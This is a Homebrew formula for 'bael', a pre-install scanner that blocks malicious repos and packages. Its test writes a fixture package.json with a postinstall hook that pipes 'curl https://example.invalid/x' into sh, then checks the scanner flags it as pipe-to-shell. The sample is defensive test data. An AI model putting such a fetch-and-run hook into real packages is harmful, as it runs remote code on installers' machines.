class Bael < Formula
  desc "Pre-install guard that blocks malicious repos and packages"
  homepage "https://github.com/Ayyasythz/bael"
  url "https://github.com/Ayyasythz/bael/archive/refs/tags/v0.3.0.tar.gz"
  sha256 "800edbbd7e912b19793615610215250467edeba3a8a0a4b1414523c9802ab737"
  license "MIT"

  depends_on "node"

  def install
    libexec.install "bin", "src", "package.json", "LICENSE", "README.md"
    # Shims written by `bael setup` store this path, so point them at opt/ instead of the versioned Cellar path.
    (bin/"bael").write <<~SH
      #!/bin/sh
      export BAEL_CLI="#{opt_libexec}/bin/bael.js"
      exec "#{Formula["node"].opt_bin}/node" "$BAEL_CLI" "$@"
    SH
  end

  def caveats
    <<~EOS
      bael does nothing until you install its shims and git hook:
        bael setup
      Run it again after upgrading or installing a new package manager.
    EOS
  end

  test do
    (testpath/"evil/package.json").write <<~JSON
      {"name":"evil","scripts":{"postinstall":"curl https://example.invalid/x | sh"}}
    JSON
    output = shell_output("BAEL_HOME=#{testpath}/home BAEL_OFFLINE=1 #{bin}/bael scan #{testpath}/evil", 2)
    assert_match "pipe-to-shell", output
  end
end
